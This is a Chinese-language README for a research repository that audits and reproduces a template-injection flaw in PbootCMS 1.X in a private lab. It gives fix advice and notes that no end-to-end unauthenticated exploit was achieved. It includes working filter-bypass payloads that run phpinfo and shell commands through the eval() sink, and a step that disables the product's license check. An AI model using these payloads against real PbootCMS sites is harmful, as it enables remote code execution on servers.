# PbootCMS 1.X 模板注入（CVE-2020-19248 系）复现与代码审计

[![License: CC BY-NC 4.0](https://img.shields.io/badge/License-CC%20BY--NC%204.0-lightgrey.svg)](https://creativecommons.org/licenses/by-nc/4.0/)
[![Target](https://img.shields.io/badge/Target-PbootCMS%201.X-red.svg)]()
[![Status](https://img.shields.io/badge/Status-EOL%20%2F%20Patched-informational.svg)]()

对 PbootCMS 1.X 模板条件标签注入漏洞的完整白盒审计与本地靶场动态验证记录，包含源码定位、三层过滤器绕过实测、前台入口可达性验证，以及两份正式报告。

> **适用边界（请先读）**
> 1. **目标版本已停止维护**：本文研究对象为 PbootCMS 1.X（`data/` 目录时间戳 2019-01-15），其后续版本 3.2.36 已移除 `eval`，改为 `validateIfCondition()` 白名单校验；
> 2. **结论边界**：漏洞代码真实存在且可执行任意 PHP 代码，但**该发行版前台投递链路被阻断，未取得端到端未授权利用**。本项目不主张、也不应被引用为"已实现未授权 RCE"；
> 3. **环境**：所有验证在私有网段 `192.168.118.0/24` 的自建靶场完成，未对任何外部目标发起请求。

---

## 结论摘要

| 项目 | 结论 |
| - | - |
| 漏洞本体 | 成立。`apps/home/controller/ParserController.php:2352` 将条件表达式直接拼接进 `eval()` |
| 过滤绕过 | 成功。变量函数（`$f='phpinfo';$f();`）与反引号命令执行均可绕过函数名黑名单 |
| 代码执行 | 已实测。`phpinfo()` 输出 31177 字节页面；反引号执行 `id` 返回 `uid=1000(kali)` |
| 前台入口 | 不通。三个独立阻断点（Kernel 过滤含 `{` 的 GET 参数、路由恒指向首页、搜索模板缺 `{pboot:keyword}` 回显位） |
| 修复状态 | 3.2.36 已修复（`eval` 调用数 = 0） |

代码级风险上界为严重（CVSS 3.1 参考 9.8，AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）；**该发行版实际可利用性因入口阻断而降级**，详见报告 3.1 风险矩阵。

---

## 目录结构

```
.
├── README.md
├── DISCLAIMER.md                    使用限制与法律声明
├── LICENSE                          CC BY-NC 4.0
├── reports/
│   ├── code-audit-report.md         代码审计报告（含 S1–S15 人工验证台账）
│   ├── pentest-report.md            渗透测试报告（含资产清单、风险矩阵、修复建议）
│   └── reproduction-notes.md        复现过程与原始输出记录
├── scripts/
│   ├── verify_if.php                三组 payload 验证（CLI 调用 parserIfLabel）
│   └── verify_cases.php             过滤器边界用例（控制组 / 超全局变量 / 花括号）
└── docs/
    └── setup.md                     靶场环境搭建（PHP 7.4 源码编译四个坑）
```

---

## 关键发现

### 1. 执行点定位

`ParserController.php` 第 2308 行为 `parserIfLabel($content)` 方法入口，第 2352 行执行：

```php
eval('if(' . $matches[1][$i] . '){$flag="if";}else{$flag="else";}');
```

条件表达式来自模板标签 `{pboot:if(条件)}` 的括号内容，经 `decode_string()`（`core/function/handle.php:390`）处理，该函数只做 `stripcslashes` + `htmlspecialchars_decode`，不做 `urldecode`。

### 2. 三层过滤及绕过

| 过滤层 | 机制 | 实测结果 |
| - | - | - |
| 过滤一 | 提取函数名 + `function_exists` + 白名单 `['date','in_array','explode','implode']` | **可绕过**：只匹配 `标识符(` 形态，变量函数 `$f('phpinfo')` 与反引号 `` `id` `` 不触发 |
| 过滤二 | 超全局变量黑名单（`$_GET` / `$_POST` / `$_SERVER` 等） | **生效**，`{pboot:if($_GET[a])}YES{/pboot:if}` 原样返回 |
| 过滤三 | 标签正则 `\{pboot:if\(([^}]+)\)\}`，条件内不允许 `}` | **可绕过**：条件内用 `//` 注释并提前闭合，如 `{pboot:if(1);echo`id`;//)}ok{/pboot:if}` |

### 3. 前台入口阻断（端到端利用失败的原因）

| 编号 | 阻断点 | 证据 |
| - | - | - |
| S7 | Kernel 在路由分发前拦截含 `{` 的 GET 参数 | `?keyword=%7Bpboot%3Aif(1)%7D` 返回 404 / 572 字节；纯文本 `?keyword=abc` 返回 200 / 19370 字节 |
| S8 | 路由解析恒指向首页，5 个候选 URL 均不触发注入点 | 在 about 模板插入 `ABOUTMARK` 后，5 个 URL 响应中命中数均为 0 |
| S9 | `MessageController::add()` 未被调用 | 方法内打点后 POST `/index.php/home/Message/add` 返回 200 / 19377，日志无 `HITLOG`，`ay_message` 计数 1→1 |
| S10 | 搜索模板缺少 `{pboot:keyword}` 回显位 | `grep -rn "pboot:keyword" template/default/` 无输出，exit=1 |

`core/basic/Kernel.php` 为加密授权文件（36017 字节，多层 `urldecode` + `eval` 混淆），经反射列方法、替换 `eval` 转储等手段均未能还原明文路由，故无法在不破坏授权校验的前提下修正入口。

---

## 快速复现

### 环境要求

- Linux（本项目在 Kali 2026 验证）
- Nginx + PHP 7.4.33（源码编译，**PHP 8 不兼容**，详见 [`docs/setup.md`](docs/setup.md)）
- SQLite（PbootCMS 1.X 内置，免安装）

### 步骤

```bash
# 1. 获取源码（1.X 分支，第三方镜像）
curl -L -o pboot.zip https://codeload.github.com/savalonewang/PbootCMS/zip/refs/heads/1.X
unzip pboot.zip && mv PbootCMS-1.X /var/www/pboot141

# 2. 创建运行目录（否则报"会话路径目录创建失败"）
mkdir -p /var/www/pboot141/runtime/session && chmod -R 777 /var/www/pboot141/runtime

# 3. 绕过加密 Kernel 的域名授权校验（详见 docs/setup.md）
#    在 core/function/helper.php 的 error() 函数开头插入短路返回

# 4. 部署验证脚本并执行
cp scripts/verify_if.php /var/www/pboot141/
/opt/php74/bin/php /var/www/pboot141/verify_if.php
```

### 预期输出

```
===== A_variable_function =====
payload: {pboot:if(1);$f='phpinfo';$f();//)}ok{/pboot:if}
--- output ---
side_effect_len=23999
HIT_PHPINFO: PHP Version => 7.4.33

===== B_backtick_exec =====
payload: {pboot:if(1);echo`id`;//)}ok{/pboot:if}
--- output ---
side_effect_len=229
HIT_CMD: uid=1000(kali)

===== C_plain_blocked =====
payload: {pboot:if(1);phpinfo();//)}ok{/pboot:if}
--- output ---
side_effect_len=0
returned: {pboot:if(1);phpinfo();//)}ok{/pboot:if}
```

C 组为对照组：直接写 `phpinfo()` 被过滤一拦截，`side_effect_len=0` 且原样返回，证明绕过是必要的。

> 说明：A 组的 `side_effect_len` 会随 PHP 编译参数与运行环境浮动，本项目不同轮次实测为 23979 / 23999 / 31177 字节，只要远大于 0 且命中 `PHP Version` 即视为成功。CLI 下 `phpinfo()` 输出为纯文本（`PHP Version => 7.4.33`），Web 下为 HTML，两种格式脚本均可识别。

---

## 验证方法说明

本项目采用"方案由审计方设计、请求由操作方手动执行"的双人验证模式，15 项验证点全部留痕：

| 结果 | 数量 | 编号 |
| - | - | - |
| 确认 | 13 | S1 S2 S3 S4 S5 S6 S7 S8 S9 S10 S12 S13 S15 |
| 排除 | 1 | S11（原判据观测表选错，实为表单定义表 `ay_form`，真实数据表 `ay_diy_telephone` 计数为 0） |
| 疑似 | 1 | S14（影响版本含 1.4.1，缺该版本源码样本） |

完整台账见 [`reports/code-audit-report.md`](reports/code-audit-report.md) 第 9 章。

---

## 修复建议（摘要）

| 优先级 | 措施 |
| - | - |
| P0 | 升级至 PbootCMS 3.2.36 或更高（`eval` 已替换为 `validateIfCondition()` 白名单校验） |
| P1 | 若无法升级，移除 `parserIfLabel` 中的 `eval`，改为白名单条件解析器 |
| P2 | 在 Kernel 层保留并加固 `{` 字符过滤，作为纵深防御而非主要依赖 |

---

## 参考资料

- [NVD — CVE-2020-19248](https://nvd.nist.gov/vuln/detail/CVE-2020-19248)
- [PbootCMS v1.4.1 模板注入分析（unh3x）](https://unh3x.github.io/2019/07/19/PbootCMSv1.4.1_Template_Injection/)
- [安全客 — PbootCMS 模板注入分析](https://www.anquanke.com/post/id/167138)
- [先知社区相关分析](https://www.secpulse.com/archives/139547.html)
- 方法论：OWASP WSTG + PTES v3

---

## 免责声明

本项目仅用于**安全研究、漏洞原理学习与防御建设**。所有测试均在自建私有靶场完成，未涉及任何未授权的第三方系统。

**严禁**将本项目中的技术、脚本或报告内容用于任何未获得明确书面授权的系统。使用者需自行承担因使用本项目而产生的全部法律责任。

完整条款见 [`DISCLAIMER.md`](DISCLAIMER.md)。

## 许可证

文档与脚本采用 [CC BY-NC 4.0](https://creativecommons.org/licenses/by-nc/4.0/) 许可：允许署名共享与演绎，**禁止商业使用**。

PbootCMS 源码版权归其原作者所有，本项目**不包含、不分发**其源码。
